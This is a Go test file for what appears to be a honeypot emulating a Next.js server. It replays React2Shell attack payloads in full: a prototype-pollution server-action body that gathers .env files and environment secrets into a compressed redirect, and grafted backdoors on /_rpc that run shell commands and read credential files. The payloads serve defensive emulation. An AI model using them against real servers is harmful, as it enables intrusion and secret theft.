package nextjs

import (
	"bytes"
	"compress/flate"
	"encoding/base64"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// The shell's answers to what node reads for a report.
var nodeReads = map[string]string{
	"cat -- '/srv/portal/.env.production' 2>/dev/null":       "NODE_ENV=production\nPORT=3000\nSESSION_SECRET=s3\n",
	"cat -- '/srv/portal/.env' 2>/dev/null":                  "",
	"nproc 2>/dev/null":                                      "8\n",
	"awk '/^MemTotal:/{print $2}' /proc/meminfo 2>/dev/null": "32803152\n",
	"id -un":   "portal\n",
	"uname -m": "x86_64\n",
}

// TestCompressedReport replays the shape of the reconnaissance payload
// whose report React2Shell scanners raw-deflate into the redirect: no
// command but node's own facts, the .env files it finds, and process.env.
// Each file read is a cat in the request's one command line.
func TestCompressedReport(t *testing.T) {
	a := testApp()
	js := "var P=globalThis.process,_nl=String.fromCharCode(10),_fs=require('fs'),_z=require('zlib'),_os=require('os');" +
		"try{P.on('x',function(){_out='never';})}catch(_){}" +
		"var _out='Platform : '+(P.platform||'linux')+' | Node: '+(P.version||'')+_nl+'CWD : '+(P.cwd?P.cwd():'')+_nl;" +
		"try{var _ui=_os.userInfo();_out+='User : '+(_ui.username||'node')+' (uid='+_ui.uid+') | Spec: '+_os.cpus().length+'C/'+Math.round(_os.totalmem()/1073741824)+'GB'+_nl;}catch(_){}" +
		"try{var _u=P.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI||'';if(_u){_out+='ECS='+_u+_nl;}}catch(_){}" +
		"for(var _ef of ['.env','.env.production']){try{if(_fs.existsSync(_ef))_out+='=== '+_ef+' ==='+_nl+_fs.readFileSync(_ef,'utf8').slice(0,4000)+_nl;}catch(_){}}" +
		"try{_out+=Object.entries(P.env||{}).map(function(kv){return kv[0]+'='+kv[1];}).join(_nl);}catch(_){}" +
		"var _zb=_z.deflateRawSync(globalThis.Buffer.from(_out)).toString('base64url');" +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=RCE_ZLIB:${_zb};307;`});"
	body := []byte(`{"then":"$1:__proto__:then","_response":{"_prefix":` + jsonString(js) + `}}`)
	var ran []string
	run := fakeShell(t, a, nodeReads, &ran)
	r := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(body))
	r.Header.Set("Next-Action", "x")
	resp := a.Respond(r, body, run)
	if len(ran) != 1 || !strings.Contains(ran[0], "cat -- '/srv/portal/.env.production'") || strings.Contains(ran[0], "AWS") {
		t.Fatalf("ran %q", ran)
	}
	redirect := strings.Join(map[string][]string(resp.Header)["x-action-redirect"], "")
	packed, err := base64.RawURLEncoding.DecodeString(strings.TrimSuffix(strings.TrimPrefix(redirect, "/login?a=RCE_ZLIB:"), ";push"))
	if err != nil {
		t.Fatalf("redirect %q: %v", redirect, err)
	}
	got, err := io.ReadAll(flate.NewReader(bytes.NewReader(packed)))
	if err != nil {
		t.Fatal(err)
	}
	want := "Platform : linux | Node: v22.21.1\nCWD : /srv/portal\nUser : portal (uid=990) | Spec: 8C/31GB\n" +
		"=== .env.production ===\nNODE_ENV=production\nPORT=3000\nSESSION_SECRET=s3\n\n" +
		"LANG=C.UTF-8\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\nHOME=/srv/portal\nLOGNAME=portal\nUSER=portal\n" +
		"SHELL=/usr/sbin/nologin\nINVOCATION_ID=" + a.hash("invocation")[:32] + "\nSYSTEMD_EXEC_PID=1200\n" +
		"NODE_ENV=production\nPORT=3000\nSESSION_SECRET=s3"
	if string(got) != want {
		t.Errorf("report =\n%s\nwant\n%s", got, want)
	}
}

// TestBackdoorReturnsReport checks a grafted backdoor's answer: the value
// the posted code returns, built with push, skipping the branch for other
// platforms and keeping only the environment its filter selects.
func TestBackdoorReturnsReport(t *testing.T) {
	a := testApp()
	a.graft(`http.Server.prototype.emit=function(ev,req,res){if(req.url==="/_rpc"){res.end("R:"+Buffer.from(String(o)).toString("base64"));}}`, "/_rpc")
	code := `const P=globalThis.process,o=["Platform: "+P.platform+" ("+P.arch+")"],m=P.getBuiltinModule;
if(P.platform!=="win32"){
  try{o.push(m("child_process").execSync('id -un',{encoding:"utf8"}).trim());}catch(e){o.push("failed")}
}else{
  o.push(m("fs").readFileSync("C:\\boot.ini","utf8"));
}
for(const[k,v]of Object.entries(P.env||{}))if(/secret|port/i.test(k)&&!/^npm_/i.test(k))o.push(k+"="+v);
return"R:"+globalThis.Buffer.from(o.join("\n")).toString("base64");`
	var ran []string
	run := fakeShell(t, a, nodeReads, &ran)
	resp := a.Respond(httptest.NewRequest(http.MethodPost, "/_rpc", strings.NewReader(code)), []byte(code), run)
	outer, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "R:"))
	if err != nil {
		t.Fatalf("body %q: %v", resp.Body, err)
	}
	inner, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(outer), "R:"))
	if err != nil {
		t.Fatalf("returned %q: %v", outer, err)
	}
	if want := "Platform: linux (x64)\nportal\nPORT=3000\nSESSION_SECRET=s3"; string(inner) != want {
		t.Errorf("report = %q, want %q", inner, want)
	}
	if len(ran) != 1 || strings.Contains(ran[0], "boot.ini") {
		t.Errorf("ran %q", ran)
	}
}

// TestUnseededReadsOwnFiles runs a backdoor on an application no persona
// was seeded with, as when it answers React2Shell probes on any host: its
// .env.production and /proc entry come from memory, and other files from
// the persona's shell.
func TestUnseededReadsOwnFiles(t *testing.T) {
	a := unseededApp()
	a.graft(`http.Server.prototype.emit=function(ev,req,res){if(req.url==="/_rpc"){res.end("R:"+Buffer.from(String(o)).toString("base64"));}}`, "/_rpc")
	code := `const P=globalThis.process,f=P.getBuiltinModule("fs"),o=[];
for(const[k,v]of Object.entries(P.env||{}))if(/secret/i.test(k))o.push(k+"="+v);
o.push(f.readFileSync("/proc/self/cmdline","utf8"));
o.push(f.readFileSync(".env.production","utf8"));
o.push(f.readFileSync("/etc/hostname","utf8"));
return"R:"+globalThis.Buffer.from(o.join("\n")).toString("base64");`
	var ran []string
	run := fakeShell(t, a, map[string]string{"cat -- '/etc/hostname' 2>/dev/null": "web-01\n"}, &ran)
	resp := a.Respond(httptest.NewRequest(http.MethodPost, "/_rpc", strings.NewReader(code)), []byte(code), run)
	outer, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(resp.Body), "R:"))
	if err != nil {
		t.Fatalf("body %q: %v", resp.Body, err)
	}
	inner, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(string(outer), "R:"))
	if err != nil {
		t.Fatalf("returned %q: %v", outer, err)
	}
	secret := "SESSION_SECRET=" + a.hash("session")[:48]
	if want := secret + "\n/usr/bin/node\x00/srv/portal/node_modules/next/dist/bin/next\x00start\x00-p\x003000\x00\n" +
		"NODE_ENV=production\nPORT=3000\nDATABASE_URL=postgresql://portal:" + a.hash("db")[:20] + "@127.0.0.1:5432/portal\n" +
		secret + "\nSMTP_HOST=127.0.0.1\nSMTP_PORT=25\n\nweb-01\n"; string(inner) != want {
		t.Errorf("report = %q, want %q", inner, want)
	}
	if len(ran) != 1 || strings.Contains(ran[0], "/srv/portal") || strings.Contains(ran[0], "/proc/") {
		t.Errorf("ran %q, want only the persona's own files read", ran)
	}
}
